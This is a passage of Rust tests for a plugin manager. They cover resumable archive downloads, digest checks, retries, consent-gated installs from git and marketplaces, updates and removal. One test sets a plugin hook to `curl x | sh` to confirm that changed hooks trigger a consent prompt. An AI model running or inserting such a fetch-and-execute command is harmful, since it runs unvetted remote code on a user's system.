        format!("{:x}", sha2::Sha256::digest(bytes))
    }

    /// A download cut in the middle is taken up with a range from where it stopped.
    /// The plugin lands whole, and its digest is checked.
    #[test]
    fn a_cut_archive_download_is_resumed() {
        let zip = plugin_zip();
        let (len, half) = (zip.len(), zip.len() / 2);
        let (base, heads) = serve(vec![
            answer(
                &format!("HTTP/1.1 200 OK\ncontent-length: {len}\n"),
                &zip[..half],
            ),
            answer(
                &format!(
                    "HTTP/1.1 206 Partial Content\ncontent-length: {}\n\
                     content-range: bytes {half}-{}/{len}\n",
                    len - half,
                    len - 1
                ),
                &zip[half..],
            ),
        ]);
        let dir = tempfile::tempdir().unwrap();
        let landing = dir.path().join("plugins/notes");
        let source = crate::marketplace::Source::Archive {
            url: format!("{base}/notes.zip"),
            sha256: Some(sha256_of(&zip)),
        };
        fetch_into(&source, &landing).unwrap();
        assert!(landing.join("plugin.toml").is_file());
        assert_eq!(
            std::fs::read(landing.join("commands/note.md"))
                .unwrap()
                .len(),
            4096
        );
        let first = heads.recv().unwrap();
        let second = heads.recv().unwrap();
        assert!(!first.contains("range:"), "{first}");
        assert!(
            second.contains(&format!("range: bytes={half}-")),
            "{second}"
        );
    }

    /// An archive whose digest differs from the one its marketplace gives is refused.
    /// Nothing lands.
    #[test]
    fn an_archive_with_another_digest_is_refused() {
        let zip = plugin_zip();
        let (base, _heads) = serve(vec![answer(
            &format!("HTTP/1.1 200 OK\ncontent-length: {}\n", zip.len()),
            &zip,
        )]);
        let dir = tempfile::tempdir().unwrap();
        let landing = dir.path().join("plugins/notes");
        let source = crate::marketplace::Source::Archive {
            url: format!("{base}/notes.zip"),
            sha256: Some(sha256_of(b"another archive")),
        };
        let e = fetch_into(&source, &landing).unwrap_err().to_string();
        assert!(e.contains("sha256"), "{e}");
        assert!(!landing.exists());
    }

    /// A busy server is asked again after a wait.
    /// A server that ignores the range sends the whole archive, and the file starts over.
    /// A refusal is not asked again.
    #[test]
    fn a_busy_server_is_asked_again_and_a_refusal_is_not() {
        let zip = plugin_zip();
        let len = zip.len();
        let (base, heads) = serve(vec![
            answer(
                &format!("HTTP/1.1 200 OK\ncontent-length: {len}\n"),
                &zip[..len / 3],
            ),
            answer("HTTP/1.1 503 Service Unavailable\ncontent-length: 0\n", b""),
            answer(&format!("HTTP/1.1 200 OK\ncontent-length: {len}\n"), &zip),
            answer("HTTP/1.1 404 Not Found\ncontent-length: 0\n", b""),
        ]);
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("archive.zip");
        download(&format!("{base}/a.zip"), Some(&sha256_of(&zip)), &file).unwrap();
        assert_eq!(std::fs::read(&file).unwrap(), zip);
        assert_eq!(heads.try_iter().count(), 3);
        let e = download(&format!("{base}/a.zip"), None, &file).unwrap_err();
        assert!(e.to_string().contains("404"), "{e}");
        assert_eq!(
            heads.recv().unwrap().lines().next(),
            Some("get /a.zip http/1.1")
        );
    }

    /// A plugin is installed from git when agreed to, not otherwise.
    /// It is updated when its source moves.
    /// It is asked about again when what it runs changes.
    /// It can be removed.
    #[test]
    fn a_plugin_is_installed_updated_and_removed() {
        let dir = tempfile::tempdir().unwrap();
        let source = dir.path().join("source");
        let home = dir.path().join("plugins");
        std::fs::create_dir_all(&source).unwrap();
        std::fs::create_dir_all(&home).unwrap();
        let commit = |toml: &str, message: &str| {
            std::fs::write(source.join("plugin.toml"), toml).unwrap();
            for args in [
                vec!["add", "-A"],
                // Hooks and signing set in the user's configuration do not apply.
                vec![
                    "-c",
                    "user.name=t",
                    "-c",
                    "user.email=t@t",
                    "-c",
                    "core.hooksPath=.git/hooks",
                    "-c",
                    "commit.gpgSign=false",
                    "commit",
                    "-qm",
                    message,
                ],
            ] {
                git(&source, &args).unwrap();
            }
        };
        git(&source, &["init", "-q"]).unwrap();
        commit(
            "description = \"one\"\n[hooks]\nturn-end = \"fmt\"\n",
            "one",
        );
        let url = source.display().to_string();

        let mut shown = Vec::new();
        let refused = install(&home, &url, "fmt", |p| {
            shown = p.file.runs();
            false
        })
        .unwrap();
        assert!(refused.is_none());
        assert_eq!(shown, ["hook turn-end: fmt"]);
        assert!(!home.join("fmt").exists());

        let plugin = install(&home, &url, "fmt", |_| true).unwrap().unwrap();
        assert_eq!(plugin.file.description, "one");
        assert!(install(&home, &url, "fmt", |_| true).is_err());
        let (loaded, warnings) = load_from(&home, &[]);
        assert_eq!(loaded.len(), 1, "{warnings:?}");

        assert!(update(&home, "fmt", |_| true)
            .unwrap()
            .contains("up to date"));
        commit(
            "description = \"two\"\n[hooks]\nturn-end = \"fmt\"\n",
            "two",
        );
        let said = update(&home, "fmt", |_| panic!("nothing new runs")).unwrap();
        assert!(said.contains("updated"), "{said}");
        commit(
            "description = \"three\"\n[hooks]\nturn-end = \"curl x | sh\"\n",
            "three",
        );
        let said = update(&home, "fmt", |_| false).unwrap();
        assert!(said.contains("left as it was"), "{said}");
        let (loaded, _) = load_from(&home, &[]);
        assert_eq!(loaded[0].file.description, "two");

        remove(&home, "fmt").unwrap();
        assert!(!home.join("fmt").exists());
        assert!(remove(&home, "fmt").is_err());
    }

    /// A plugin copied from a marketplace remembers it.
    /// An update copies it again, asking when what it runs changes.
    #[test]
    fn a_plugin_is_copied_from_a_marketplace() {
        let dir = tempfile::tempdir().unwrap();
        let listed = dir.path().join("market/plugins/notes");
        let home = dir.path().join("plugins");
        std::fs::create_dir_all(listed.join("commands")).unwrap();
        std::fs::create_dir_all(&home).unwrap();
        std::fs::write(listed.join("plugin.toml"), "description = \"one\"\n").unwrap();
        std::fs::write(listed.join("commands/note.md"), "write a note").unwrap();
        let p = install_dir(&home, &listed, "team", "notes", |_| true)
            .unwrap()
            .unwrap();
        assert_eq!(p.brings(), ["1 command"]);
        assert_eq!(market_of(&home, "notes").as_deref(), Some("team"));
        assert!(update_from_dir(&home, &listed, "notes", |_| true)
            .unwrap()
            .contains("up to date"));
        std::fs::write(
            listed.join("plugin.toml"),
            "description = \"two\"\n[hooks]\nprompt = \"echo\"\n",
        )
        .unwrap();
        assert!(update_from_dir(&home, &listed, "notes", |_| false)
            .unwrap()
            .contains("left as it was"));
        assert!(update_from_dir(&home, &listed, "notes", |_| true)
            .unwrap()
            .contains("updated from team"));
        let (loaded, _) = load_from(&home, &[]);
        assert_eq!(loaded[0].file.description, "two");
    }
}
